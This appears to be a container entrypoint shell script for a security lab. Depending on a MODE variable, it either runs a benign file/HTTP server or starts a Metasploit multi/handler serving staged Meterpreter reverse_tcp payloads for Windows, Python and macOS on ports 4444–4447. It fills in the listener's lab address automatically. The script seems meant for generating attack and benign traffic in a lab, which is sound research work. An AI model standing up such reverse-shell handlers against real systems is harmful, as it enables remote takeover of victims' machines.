#!/bin/sh
# attack modes: Metasploit exploit/multi/handler (no database) serving one staged reverse_tcp payload:
#   attack -> windows/meterpreter/reverse_tcp :4444, attack-python -> python/meterpreter/reverse_tcp :4445,
#   attack-osx -> osx/x64/meterpreter/reverse_tcp :4446, attack-x64 -> windows/x64/meterpreter/reverse_tcp :4447
# benign: a file service that sends length-prefixed benign files, and a plain HTTP server.
cd /usr/src/metasploit-framework
if [ "$MODE" = benign ]; then
  exec python3 /lab/benign_server.py
fi
# LHOST is the handler's own lab address (written into the stage's transport config)
IP=$(getent hosts "$(hostname)" | awk '{print $1; exit}')
sed "s/__LHOST__/$IP/" "/lab/handler-$MODE.rc" > /tmp/handler.rc
exec ./msfconsole -q -n -r /tmp/handler.rc
